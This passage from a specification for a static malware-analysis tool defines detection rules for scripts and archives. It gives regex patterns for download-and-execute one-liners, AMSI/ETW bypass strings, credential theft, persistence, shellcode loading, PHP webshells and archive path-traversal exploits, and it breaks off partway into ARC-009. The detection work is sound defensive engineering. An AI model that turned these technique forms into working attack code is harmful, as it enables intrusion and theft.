> **Preprocessing (feature extraction, not counted):** The text is normalised once and checks look at both the raw and the normalised text: (1) PowerShell backtick removal (`` I`E`X `` → `IEX`), (2) removing `^` escapes (BAT), (3) folding simple string concatenations (`'Down'+'load'` → `Download`; `"a" & "b"` → `"ab"`), (4) decoding `[char]NN`, `Chr(NN)`, `String.fromCharCode(…)` sequences with constant numbers, (5) case normalisation. These are pure text transformations; no code is executed (PRD 2.2). Evidence from the normalised text is of the `decoded-string` kind.

#### SCR-001 — Encoded script (VBE / JSE)
`Type:` script_group, text, unknown · `Sev.:` medium · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1027.010 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** The `#@~^[A-Za-z0-9+/]{6}==` start signature and the `==^#~@` end. Decoded with the Script Encoder table to produce a `vbs`/`js` child.
- **Rationale:** The Microsoft Script Encoder exists only to hide source; legitimate use today is very limited.
- **FP:** Low.

#### SCR-002 — PowerShell EncodedCommand
`Type:` script_group, cmdline · `Sev.:` high · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1059.001, T1027.010 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** `(?:powershell|pwsh)(?:\.exe)?[^\n]{0,200}?\s-(?:e|ec|en|enc|enco|encod|encode|encoded|encodedc\w*)\s+([A-Za-z0-9+/=]{16,})`. The argument is base64-decoded + UTF-16LE-decoded; on success a `ps1` child is produced. Evidence: the first 240 characters of the decoded text.
- **Rationale:** Used to hide the command; almost standard in attack chains.
- **FP:** Low-medium (some administration tools).
- **Suppresses:** STR-012.

#### SCR-003 — Dynamic code execution (IEX / eval / Execute)
`Type:` script_group, cmdline, html_script, pdf_js · `Sev.:` medium → high: the argument is a value coming from the network or from decoding (`DownloadString`, `FromBase64String`, `atob`, `unescape`, `responseText` in the same expression) · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1059, T1027 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** PS: `\bIEX\b`, `Invoke-Expression`, `&\s*\(\s*(?:gal|Get-Alias)\s+i\?x`, `\.\s*\(\s*\$\w+\)`, `\[ScriptBlock\]::Create`, `\$ExecutionContext\.InvokeCommand\.(?:InvokeScript|NewScriptBlock)`; VBS: `\bExecute(?:Global)?\b`, `\bEval\s*\(`; JS: `\beval\s*\(`, `new\s+Function\s*\(`, `setTimeout\s*\(\s*["'\w]`, `\[\s*["']constructor["']\s*\]`; Python: `\bexec\s*\(`, `\beval\s*\(`, `compile\(.*'exec'\)`.
- **Rationale:** Executing code generated at run time is the foundation of multi-layer obfuscation.
- **FP:** Medium (JS frameworks and template engines use `new Function`).

#### SCR-004 — Download cradle (download expression)
`Type:` script_group, cmdline, html_script, pdf_js · `Sev.:` medium · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: download_exec`) · `ATT&CK:` T1105 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** PS: `Net\.WebClient`, `\.Download(?:String|File|Data)(?:Async)?\(`, `Invoke-WebRequest`, `\biwr\b`, `Invoke-RestMethod`, `\birm\b`, `Start-BitsTransfer`, `System\.Net\.Http\.HttpClient`, `\[System\.Net\.WebRequest\]::Create`; VBS/JS: `MSXML2\.(?:Server)?XMLHTTP`, `WinHttp\.WinHttpRequest`, `Microsoft\.XMLHTTP`, `XMLHttpRequest` (only in a WSH context, with `ActiveXObject`); `ADODB\.Stream`; BAT/sh: `\bcurl(?:\.exe)?\s+[^\n]*(?:-o|-O|--output|>)`, `\bwget\s`, `certutil[^\n]*-urlcache`, `bitsadmin[^\n]*/transfer`; Python: `urllib\.request\.urlopen`, `requests\.get\(`. Evidence: expression + URL if any. **Escalation to high:** the same script also starts a process with a hidden window (`Start-Process`/`saps`/`start` with `-WindowStyle Hidden` or a prefix form such as `-w h`, WSH `.Run(cmd, 0)`, `CreateNoWindow = $true`); the hidden launch is added as evidence. This catches download-then-run droppers split over several statements, which SCR-005 (single expression) does not see; installers that run `msiexec` visibly stay medium.
- **Rationale:** The capability to pull a remote payload.
- **FP:** Medium (installation and update scripts).
- **Suppresses:** STR-011 (certutil/bitsadmin strings).

#### SCR-005 — Download and execute chain (single expression)
`Type:` script_group, cmdline, html_script, pdf_js · `Sev.:` critical · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: download_exec`, `override: decoded_download_execute` only if the evidence is `decoded-string`) · `ATT&CK:` T1059, T1105 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5, 11.2
- **Logic:** Within the same expression/line (in the normalised text, a window of ≤ 400 characters): (a) PS `(?:IEX|Invoke-Expression)\s*\(?\s*(?:\(\s*)?(?:New-Object\s+(?:System\.)?Net\.WebClient|\[System\.Net\.WebClient\]::new\(\))\s*\)?\s*\.DownloadString`; (b) `(?:iwr|Invoke-WebRequest|irm|Invoke-RestMethod)\s+[^|\n]{1,300}\|\s*(?:iex|Invoke-Expression)`; (c) sh `(?:curl|wget)\s+[^|\n]{1,300}\|\s*(?:ba|z)?sh\b`; (d) `mshta\s+https?://`; (e) `regsvr32[^\n]*/i:https?://[^\n]*scrobj\.dll`; (f) `msiexec[^\n]*/[iq][^\n]*https?://`; (g) in VBS/JS, `XMLHTTP` + `.responseBody`/`SaveToFile` + `.Run`/`ShellExecute`/`Exec` in the same function body (function boundaries via `Sub`/`Function`/`function` blocks). Evidence: the matching expression + URL.
- **Rationale:** Executing downloaded content directly is in the override class in CL 11.2 ("decoded download + execute chain"). It has legitimate uses (`iwr | iex` installation commands, e.g. package managers), but arriving hidden/double-layered inside a file is malicious; the PRD FR-26 critical example.
- **FP:** Low-medium (official installation one-liners: Chocolatey, rustup, Homebrew). **FP mitigation:** if the URL host is in the configuration's `installer_allowlist` (`community.chocolatey.org`, `sh.rustup.rs`, `raw.githubusercontent.com/Homebrew` …), the severity drops to high and this is written to the description (this is a base selection based on the evidence).
- **Suppresses:** SCR-003, SCR-004 (same expression).

#### SCR-006 — LOLBin / proxy execution from a script
`Type:` script_group, cmdline · `Sev.:` medium → high: a URL in the LOLBin argument or a script interpreter chain (`cmd /c powershell`, `mshta vbscript:`) · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: lolbin_exec`) · `ATT&CK:` T1218, T1202 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** The STR-011 pattern list + script-specific invocation forms: `WScript\.Shell.*\.Run\s*\(?\s*["'](?:cmd|powershell|mshta|rundll32|regsvr32|wscript|cscript|msiexec|certutil|conhost)`, `Start-Process\s+(?:-FilePath\s+)?["']?(?:cmd|powershell|mshta|rundll32)`, `subprocess\.(?:Popen|call|run)\(\s*\[?["'](?:cmd|powershell)`, `os\.system\(`.
- **Rationale:** Execution via LOLBins is a technique for defense evasion and chaining.
- **FP:** Medium.
- **Suppresses:** STR-011.

#### SCR-007 — Launching PowerShell with hiding/bypass flags
`Type:` script_group (excluding ps1), cmdline · `Sev.:` medium → high: ≥ 2 flags together · `Cat.:` capability (`dedup_key: obfuscation`) · `ATT&CK:` T1059.001, T1564.003 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** Within a `powershell` invocation: `-w(?:indowstyle)?\s+(?:h|hidden|1)`, `-ep?\s+(?:bypass|unrestricted)`, `-executionpolicy\s+(?:bypass|unrestricted)`, `-nop(?:rofile)?`, `-noni(?:nteractive)?`, `-sta`, `-c(?:ommand)?\s+["']?\s*&?\s*\{`. Flags are also caught in abbreviated forms (PowerShell parameter prefix matching).
- **Rationale:** Hiding from the user and bypassing policy.
- **FP:** Medium (administration scripts may use `-nop -ep bypass`; a single flag is medium).
- **Suppresses:** STR-012.

#### SCR-008 — AMSI / ETW / script logging bypass strings
`Type:` script_group, cmdline · `Sev.:` critical · `Cat.:` capability (`11.3/capability/anti_analysis`, `dedup_key: defense_tamper`) · `ATT&CK:` T1562.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5 (PowerShell), 6.5 AA-9
- **Logic:** In the raw + normalised text: `AmsiUtils`, `amsiInitFailed`, `amsiContext`, `AmsiScanBuffer`, `amsi\.dll` + (`VirtualProtect`|`GetProcAddress`), `System\.Management\.Automation\.(?:AmsiUtils|ScriptBlock)`, `EtwEventWrite`, `PSEtwLogProvider`, `etwProvider`.*`m_enabled`, `cachedGroupPolicySettings`, `EnableScriptBlockLogging`.*`0`, `ScriptBlockLogging` + `SetValue`. Split spellings are joined in the normalisation step (`'Am'+'siUt'+'ils'`).
- **Rationale:** The only purpose of these strings appearing in a script is to turn off security telemetry; they are not found in legitimate end-user scripts (CL 10.1 "AMSI/ETW patch" high-value technique). They also appear in attack technique documents, but those files are of a document type, not `script`.
- **FP:** Low (security research scripts, red team tools).

#### SCR-009 — Assembly loading via reflection / inline C#
`Type:` ps1, cmdline · `Sev.:` medium → high: the argument is a byte array from base64 decoding (`FromBase64String`) or from the network · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: injection`) · `ATT&CK:` T1620, T1027 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** `\[(?:System\.)?Reflection\.Assembly\]::Load(?:File|WithPartialName)?\s*\(`, `\[AppDomain\]::CurrentDomain\.Load\(`, `Add-Type\s+(?:-TypeDefinition|-MemberDefinition)`, `DllImport\(\s*["']kernel32`, `\[System\.Runtime\.InteropServices\.Marshal\]::(?:Copy|GetDelegateForFunctionPointer)`, `VirtualAlloc` (in PS text).
- **Rationale:** Running a .NET payload or shellcode without writing to disk.
- **FP:** Medium (administration scripts may use `Add-Type`).

#### SCR-010 — Embedded base64 / hex / gzip blob (inside a script)
`Type:` script_group, cmdline, html_script, pdf_js · `Sev.:` low → medium: the blob can be decoded and the result is script text or binary · → high: the result is in `EXEC_TYPES` · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1027, T1140 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** `[A-Za-z0-9+/]{200,}={0,2}` or `(?:[0-9A-Fa-f]{2}){100,}` inside a string literal, near a decode function call (`FromBase64String`, `atob`, `base64_decode`, `b64decode`, `certutil -decode`, `[Convert]::FromHex`). If the decoded result is `1F 8B`, it is unpacked together with a `GzipStream`/`DeflateStream`/`IO.Compression` indicator. A child is produced. (The script-specific, lower-threshold form of GEN-017.)
- **Rationale:** Carrying a layered payload.
- **FP:** Medium (embedded icons/certificates).
- **Suppresses:** GEN-017 (same blob), GEN-016.

#### SCR-011 — String obfuscation techniques
`Type:` script_group, cmdline, html_script, pdf_js · `Sev.:` low → medium: ≥ 3 different techniques · → high: ≥ 5 techniques or a known obfuscator signature · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1027.010 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5, 6.4 OB-10
- **Logic:** Techniques (each one counts): (a) a char-code array with ≥ 20 elements (`[char]\d+`, `Chr\(\d+\)`, `String.fromCharCode\(` with ≥ 20 arguments); (b) reversal (`-join\s*\(.*\)\[-1\.\.`, `StrReverse`, `\.split\(''\)\.reverse\(\)\.join`); (c) reordering with the format operator (`"\{\d+\}\{\d+\}"\s*-f`); (d) ≥ 10 PS backticks within words; (e) mixed-case PS cmdlets (`iNvOkE-eXpReSsIoN`: ≥ 4 case changes within a word **and** at least 3 letters different from the canonical, all-lowercase and all-uppercase spellings; `Invoke-WebRequest` does not count, ANALYST_REVIEW ANL-07); (f) BAT `%\w+:~-?\d+,-?\d+%` ≥ 10; (g) BAT `^` escapes ≥ 20; (h) a javascript-obfuscator signature (≥ 20 `_0x[a-f0-9]{4,6}` variables + string array rotation `push\(\w+\['shift'\]\(\)\)`); (i) Invoke-Obfuscation traces (`\$\{[^}]{1,3}\}`, `-bxor`, `[sTrIng]::jOIn`); (j) a line length ≥ 5000 characters; (k) ≥ 30% of variable names are random (≥ 10 characters, vowel ratio < 20%); (l) JSFuck (`[!+[]]` ≥ 50 characters with no characters other than `[]()!+`).
- **Rationale:** The more techniques, the higher the likelihood of deliberate hiding; known obfuscator signatures are rare in legitimate code (except minified JS: minify ≠ obfuscate; (j) does not count on its own).
- **FP:** Medium (minified web JS; that is why thresholds are +1 for `html_script`).

#### SCR-012 — Persistence installation in a script
`Type:` script_group, cmdline · `Sev.:` medium · `Cat.:` capability (`11.3/capability/persistence`, `dedup_key: persistence`) · `ATT&CK:` T1547.001, T1053.005, T1546.003 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** STR-015 patterns + script-specific: `New-ItemProperty\s+[^\n]*\\CurrentVersion\\Run`, `Set-ItemProperty\s+[^\n]*\\Run`, `reg(?:\.exe)?\s+add\s+[^\n]*\\(?:Run|RunOnce)\b`, `\.RegWrite\s*\(?\s*"HK(?:CU|LM)\\[^"]*\\Run`, `Register-ScheduledTask`, `New-ScheduledTaskAction`, `schtasks[^\n]*/create`, `Set-WmiInstance[^\n]*__EventFilter`, `\$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup`, `shell:startup`, sh: `crontab\s+-l.*\|.*crontab\s+-`, `>>\s*~/\.bashrc`, `systemctl\s+enable`.
- **Rationale:** Persistence capability.
- **FP:** Medium (installation scripts).
- **Suppresses:** STR-015.

#### SCR-013 — Modifying a security product from a script
`Type:` script_group, cmdline · `Sev.:` high · `Cat.:` capability (`11.3/capability/anti_analysis`, `dedup_key: defense_tamper`) · `ATT&CK:` T1562.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** STR-016 patterns (the same pattern list), in a script context.
- **Rationale:** Same as STR-016; being in a script points to intent with higher confidence (a command written to be executed).
- **FP:** Low.
- **Suppresses:** STR-016.

#### SCR-014 — Environment / sandbox check (execution guardrails)
`Type:` script_group, cmdline, html_script · `Sev.:` low → medium: ≥ 3 different checks · `Cat.:` capability (`11.3/capability/anti_analysis`, `dedup_key: anti_analysis`) · `ATT&CK:` T1497, T1480 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** `Win32_ComputerSystem`.*`(?:Model|Manufacturer|TotalPhysicalMemory)`, `Win32_BIOS`, `Win32_Processor`.*`NumberOfCores`, `(?:\$env:|%)USERDOMAIN`, `(?:\$env:|%)USERNAME` + a comparison, `PartOfDomain`, `Get-WmiObject\s+Win32_VideoController`, `Start-Sleep\s+-s(?:econds)?\s+\d{3,}`, `WScript\.Sleep\s+\d{5,}`, `timeout\s+/t\s+\d{3,}`, `ping\s+-n\s+\d{2,}\s+127\.0\.0\.1`, `ip-api\.com|ipinfo\.io|ipapi\.co|geolocation`, `Get-Culture|GetUserDefaultUILanguage`. STR-017 VM strings also count as evidence in this check (in a script context).
- **Rationale:** Sandbox evasion and target-specific execution conditions (CL 4.5).
- **FP:** Medium (inventory scripts).
- **Suppresses:** STR-017.

#### SCR-015 — Credential collection in a script
`Type:` script_group, cmdline · `Sev.:` high · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: credential_theft`) · `ATT&CK:` T1003, T1555, T1056.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5, 6.9 CP-5
- **Logic:** STR-024 patterns + a fake prompt with `Get-Credential` (`-Message` + `\$cred\.GetNetworkCredential\(\)\.Password`), `CredentialPicker`, `[Windows.Security.Credentials.PasswordVault]`, `cmdkey\s+/list`, `vaultcmd`, browser paths (STR-019) + copying (`Copy-Item`, `copy`, `shutil.copy`) in the same script.
- **Rationale:** Credential theft capability.
- **FP:** Low.
- **Suppresses:** STR-024, STR-019.

#### SCR-016 — Extracting a payload from itself (self-extract)
`Type:` script_group, cmdline · `Sev.:` medium → high: the extracted part together with decoding/execution · `Cat.:` capability (`11.3/capability/layered_obfuscation`) · `ATT&CK:` T1027.009, T1140 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5 (BAT), 4.10
- **Logic:** The script reading its own file: BAT `%~f0`, `%0` + (`findstr`, `more\s+\+\d+`, `type`, `certutil\s+-decode`); PS `\$MyInvocation\.MyCommand\.(?:Path|Definition)`, `\$PSCommandPath` + `Get-Content`/`ReadAllBytes`/`-Tail`/`Select-String`; VBS `WScript\.ScriptFullName` + `OpenTextFile`; in an LNK cmdline `\.lnk` + `findstr|Get-Content|Select-String|Seek`. Also ≥ 1 KB of base64 after a marker like `:payload`/`::` at the end of the script.
- **Rationale:** A second stage stored in a single file (CL 4.5 BAT, 4.10 LNK).
- **FP:** Low-medium (some installer BATs).

#### SCR-017 — PowerShell: suspicious .NET / COM use (memory, process)
`Type:` ps1 · `Sev.:` medium → high: all three of `VirtualAlloc` + `Marshal.Copy` + `CreateThread`/`GetDelegateForFunctionPointer` · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: injection`) · `ATT&CK:` T1055, T1620 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** Win32 API names inside PS (the PE-009/010 sets) + use of `Marshal` and `GetDelegateForFunctionPointer`; `[Byte[]]\s*\$\w+\s*=\s*0x[0-9a-f]{2}\s*,` ≥ 100 bytes (a shellcode array).
- **Rationale:** In-memory shellcode execution with PowerShell.
- **FP:** Low.

#### SCR-018 — VBScript / JScript: WSH object use
`Type:` vbs, js, wsf, sct, hta · `Sev.:` low · `Cat.:` capability · `ATT&CK:` T1059.005, T1059.007 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5
- **Logic:** These ProgIDs with `CreateObject\(|new ActiveXObject\(|GetObject\(`: `WScript.Shell`, `Shell.Application`, `Scripting.FileSystemObject`, `WScript.Network`, `Schedule.Service`, `winmgmts:`. Evidence: ProgID list.
- **Rationale:** System access by a WSH script; weak on its own but gives context (an e-mail attachment with file system + shell access).
- **FP:** High.

#### SCR-019 — HTA: hidden/minimised window and application settings
`Type:` hta · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1218.005, T1564.003 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5 (HTA)
- **Logic:** Attributes of the `<hta:application` tag: `windowstate\s*=\s*["']?minimize`, `showintaskbar\s*=\s*["']?no`, `border\s*=\s*["']?none`, `caption\s*=\s*["']?no`, `visible\s*=\s*["']?no`; also `window\.resizeTo\(\s*0\s*,\s*0`, `window\.moveTo\(\s*-\d{3,}`, `self\.close\(\)` right after execution.
- **Rationale:** The HTA running invisibly to the user; legitimate HTA tools usually present a visible interface.
- **FP:** Low-medium.

#### SCR-020 — WSF / SCT: remote script source or scriptlet registration
`Type:` wsf, sct, html, hta · `Sev.:` high · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: remote_content`) · `ATT&CK:` T1218.010, T1105 · `Lib:` defusedxml / stdlib · `Priority:` MVP · `CL:` 4.5 (WSF/SCT)
- **Logic:** `<script[^>]+src\s*=\s*["']?(?:https?:|\\\\)` (an external script in WSF/HTA/HTML); `<scriptlet>` + `<registration` + `progid=` (the Squiblydoo pattern); ≥ 2 different `language=` values in a WSF (language mixing) are additional evidence.
- **Rationale:** Remote code loading and regsvr32 proxy execution.
- **FP:** Low (an external `src` is normal in HTML — that is why for the `html` type it only counts together with `language="(?:VBScript|JScript)"`).

#### SCR-021 — BAT: self-hiding and multi-command chain
`Type:` bat · `Sev.:` low → medium: (a)+(b) together · `Cat.:` capability · `ATT&CK:` T1059.003, T1564.003 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5 (BAT)
- **Logic:** (a) Relaunching itself hidden: `start\s+(?:""\s+)?/min\s+.*%~?0`, `powershell[^\n]*-w(?:indowstyle)?\s+h[^\n]*%~?f?0`, `mshta\s+vbscript:[^\n]*CreateObject\("WScript\.Shell"\)\.Run[^\n]*,0`; (b) self-deletion: `del\s+(?:/[fq]\s+)*"?%~?f?0"?`, `\(goto\)\s*2>nul\s*&\s*del\s+"%~f0"`; (c) a BAT with a UTF-16 BOM (a trick to look garbled in an editor) → evidence.
- **Rationale:** BAT behaviour that hides from the user and leaves no trace.
- **FP:** Medium.

#### SCR-022 — Shell: system modification and covering tracks
`Type:` sh, cmdline · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1070.003, T1222.002, T1098.004 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5 (Shell)
- **Logic:** `history\s+-c`, `unset\s+HISTFILE`, `HISTFILE=/dev/null`, `chattr\s+[+-]i`, `chmod\s+(?:\+s|[0-7]*[4-7][0-7]{3})\s` (setuid), `echo\s+[^\n]*>>\s*[^\n]*authorized_keys`, `pkill\s+-9\s+(?:xmrig|kdevtmpfsi|kinsing)`, `iptables\s+-F`, `setenforce\s+0`, `/proc/sys/kernel/(?:nmi_watchdog|randomize_va_space)`. ≥ 2 indicators are required.
- **Rationale:** Common steps of Linux botnet and miner scripts (CL 4.5 Shell).
- **FP:** Medium (system administration scripts).

#### SCR-023 — Python: dynamic loading and shellcode execution
`Type:` py · `Sev.:` medium → high: `ctypes` + `VirtualAlloc`/`mmap` (`PROT_EXEC`) + a byte array · `Cat.:` capability (`11.3/capability/injection_shellcode`, `dedup_key: injection`) · `ATT&CK:` T1059.006, T1620 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.5 (Python)
- **Logic:** `marshal\.loads`, `zlib\.decompress\(\s*base64\.b64decode`, `exec\(\s*(?:zlib|base64|marshal|bytes\.fromhex|codecs\.decode)`, `ctypes\.windll\.kernel32\.(?:VirtualAlloc|RtlMoveMemory|CreateThread)`, `mmap\.mmap\(.*PROT_EXEC`, `__import__\(\s*['"](?:base64|zlib|marshal)`, PyArmor `__pyarmor__`. Note: a Python file is **not imported even for parsing**; `ast.parse()` only turns the text into a tree and does not execute code; in the MVP a regex is enough.
- **Rationale:** Python-based loader and stealer patterns.
- **FP:** Medium (`exec` + `base64` is rare in legitimate packages but exists).

#### SCR-024 — PHP / webshell patterns
`Type:` php · `Sev.:` high · `Cat.:` capability · `ATT&CK:` T1505.003 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.5 (PHP)
- **Logic:** `(?:eval|assert|create_function)\s*\(\s*(?:base64_decode|gzinflate|gzuncompress|str_rot13|\$_(?:POST|GET|REQUEST|COOKIE))`, `preg_replace\s*\(\s*['"].*/e['"]`, `(?:system|shell_exec|passthru|exec|popen|proc_open)\s*\(\s*\$_(?:POST|GET|REQUEST)`, `\$\w+\s*=\s*\$_(?:POST|GET)\[[^\]]+\];\s*@?\$\w+\(`.
- **Rationale:** A web backdoor that runs remote commands.
- **FP:** Low.

---

### 8.13 ARC — Archives and disk images

> `Type:` `archive` (`zip`, `rar`, `7z`, `cab`, `tar`, `gzip`) and `diskimage` (`iso`, `vhd`, `vhdx`, `img`) — specified separately in each check. ZIP via `zipfile` (stdlib), TAR/GZIP via the stdlib, ISO via `pycdlib` (optional; otherwise a simple ISO9660 directory reader), 7z via `py7zr` (optional), RAR via `rarfile` (optional; listing alone does not need the `unrar` binary — RAR5 headers can be listed with the stdlib). Listing VHD/VHDX content is in the NEXT phase. **Listing happens before extraction;** most checks look only at central directory/header metadata.

#### ARC-001 — Path traversal, absolute path or special entry
`Type:` archive, diskimage · `Sev.:` high → critical: the traversal target is the Startup folder or a `.exe/.lnk/.bat/.vbs/.hta` file · `Cat.:` delivery (`dedup_key: archive_exploit`) · `ATT&CK:` T1203, T1547.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.12 · `Slug:` `ARCHIVE.ENTRY.PATH_TRAVERSAL`
- **Logic:** When the entry name is normalised (with both `/` and `\` as separators): it contains a `..` component, starts with `/` or `\`, `^[A-Za-z]:` (drive letter), a NUL byte, an NTFS ADS name containing `:` (`file.txt:stream`), a symlink/hardlink entry (ZIP `external_attr >> 16` S_IFLNK; TAR `LNKTYPE`/`SYMTYPE`; RAR5 redir record). Evidence: entry name (repr). Startup path: `\\(?:AppData\\Roaming\\)?Microsoft\\Windows\\Start Menu\\Programs\\Startup\\`.
- **Rationale:** Writing outside the target during extraction (the WinRAR CVE-2025-8088/6218 class, CL 9.1). Legitimate archives do not contain `..`.
- **FP:** Low (Unix TARs with symlinks; drops to medium if the symlink target is inside the archive).

#### ARC-002 — File + folder with the same name / trailing space (CVE-2023-38831 class)
`Type:` zip, rar · `Sev.:` critical · `Cat.:` delivery (`dedup_key: archive_exploit`) · `ATT&CK:` T1203 · `Lib:` stdlib / rarfile · `Priority:` MVP · `CL:` 4.12
- **Logic:** A file entry named `X ` (trailing space or dot) and, in the same archive, `X /` (a folder) with an executable `X .cmd`/`.bat`/`.exe`/`.ps1` etc. under that folder. More generally: the same name (with trailing spaces/dots trimmed) present both as a file and as a folder.
- **Rationale:** A known WinRAR exploitation structure; it does not occur in legitimate archives.
- **FP:** Very low.

#### ARC-003 — Executable content in an archive
`Type:` archive, diskimage · `Sev.:` medium → high: the archive has ≤ 3 entries and at least one is `EXEC_TYPES`/`EXEC_EXT` (single-executable delivery) · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: container_exec`) · `ATT&CK:` T1204.002 (+ T1553.005 only for disk images and containers like 7z/RAR that do not carry MOTW) · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.11, 4.12, 11.3
- **Logic:** The entry extension is in `EXEC_EXT` **or** (if extracted) the child's real type is in `EXEC_TYPES`. Evidence: entry names and types. For ISO/IMG/VHD the severity is always at least high (a delivery container; CL 11.3 "executable inside ISO/IMG/VHD").
- **Rationale:** Archives/disk images carry executables to evade MOTW and gateways (CL 11.3 delivery signal).
- **FP:** Medium (software distribution archives; stays at medium for large, multi-file archives).

#### ARC-004 — Encrypted archive
`Type:` zip, rar, 7z · `Sev.:` medium → high: the name of at least one encrypted entry is in `EXEC_EXT` (names are not encrypted in ZIP) · `Cat.:` delivery (`11.3/delivery/container_executable`) · `ATT&CK:` T1027.013 · `Lib:` stdlib / py7zr / rarfile · `Priority:` MVP · `CL:` 4.12 · `PRD:` FR-14
- **Logic:** ZIP: `flag_bits & 0x1` or the AES extra field `0x9901`. 7z: an AES coder in the header (`06 F1 07 01`) or an encrypted header. RAR5: a file encryption extra record / archive encryption header. The password list is tried (PRD FR-14); on success the content becomes a child and "password decrypted from the list: `infected`" is written to the evidence; on failure extraction is `skipped:encrypted`.
- **Rationale:** Encryption evades gateway scanning; the password is in the e-mail body (CL 4.12).
- **FP:** Medium (confidential business documents).

#### ARC-005 — Zip bomb / excessive compression ratio
`Type:` archive · `Sev.:` high · `Cat.:` delivery · `ATT&CK:` T1027 (targets the analysis infrastructure; not T1499.004) · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.12 · `PRD:` NFR-03
- **Logic:** An entry with `file_size / compress_size ≥ 100` **and** `file_size > 10 MB` (PRD default) or a total unpacked size > 2 GB; or overlapping entries (two LFHs pointing to the same data offset — a Fifield-type bomb). The entry is not unpacked. Evidence: entry name, ratio, declared size.
- **Rationale:** Exhausting the analysis infrastructure (AV/sandbox/gateway); binary padding also looks like this when compressed (CL 4.12).
- **FP:** Low (zero-filled disk image backups).

#### ARC-006 — Hidden file + visible shortcut/executable triad
`Type:` iso, img, vhd, vhdx, zip · `Sev.:` high · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: container_exec`) · `ATT&CK:` T1564.001, T1574.001 · `Lib:` stdlib / pycdlib · `Priority:` MVP · `CL:` 4.11
- **Logic:** Hidden entry: ISO9660 file flags bit 0 (Existence/hidden), the Joliet/UDF hidden attribute, ZIP `external_attr & 0x02` (DOS hidden) or `& 0x04` (system), a name starting with `.` (Unix), excluding `__MACOSX`. Hit: ≥ 1 hidden entry **and** ≥ 1 visible `.lnk`/`.exe`/`.bat`/`.js`/`.vbs`/`.cmd` entry in the same container; if one of the hidden entries is a DLL/EXE/script, the "LNK → hidden loader" pattern is written to the description.
- **Rationale:** The classic structure of Qakbot/IcedID/BumbleBee-style container delivery (CL 4.11).
- **FP:** Low.

#### ARC-007 — Nested archive / container
`Type:` archive, diskimage · `Sev.:` low → medium: the inner container is encrypted or the nesting depth is ≥ 3 · `Cat.:` delivery · `ATT&CK:` T1027, T1553.005 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.12, 9.1
- **Logic:** Evidence if the entry's real type is `archive` or `diskimage`. Depth is computed from the artifact tree (the number of containers in this artifact's own parent chain + 1). Evidence: the chain (`zip > zip > iso`).
- **Rationale:** Used for MOTW propagation flaws (CVE-2025-0411) and filter evasion.
- **FP:** Medium (backup archives).

#### ARC-008 — Deception in a file name inside an archive (double extension / RTLO / whitespace / homoglyph)
`Type:` archive, diskimage · `Sev.:` the severity of the highest triggered sub-check (the GEN-002/003/004/005 rules are applied to entry names) · `Cat.:` delivery (`11.3/delivery/double_ext_rtlo_icon`) · `ATT&CK:` T1036.007, T1036.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.12
- **Logic:** The GEN-002..005 logic is applied to the container's **entry names** (including entries that were not extracted — the only way for entries that were not extracted because of encryption or limits). For extracted children GEN-002..005 runs again with the same name; to prevent double counting, ARC-008 does not add an entry as evidence if its child was extracted.
- **Rationale:** Deceptive names are effective inside containers too; the only visibility for entries that cannot be extracted.
- **FP:** Same as GEN-002..005.

#### ARC-009 — ZIP structure anomaly (LFH / CD mismatch, concatenated ZIP, prepend)
`Type:` zip, ooxml, jar, apk · `Sev.:` medium → high: there is an executable entry in the second archive (not shown by the CD) · `Cat.:` structure (`dedup_key: archive_exploit`) · `ATT&CK:` T1027 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.12, 9.1
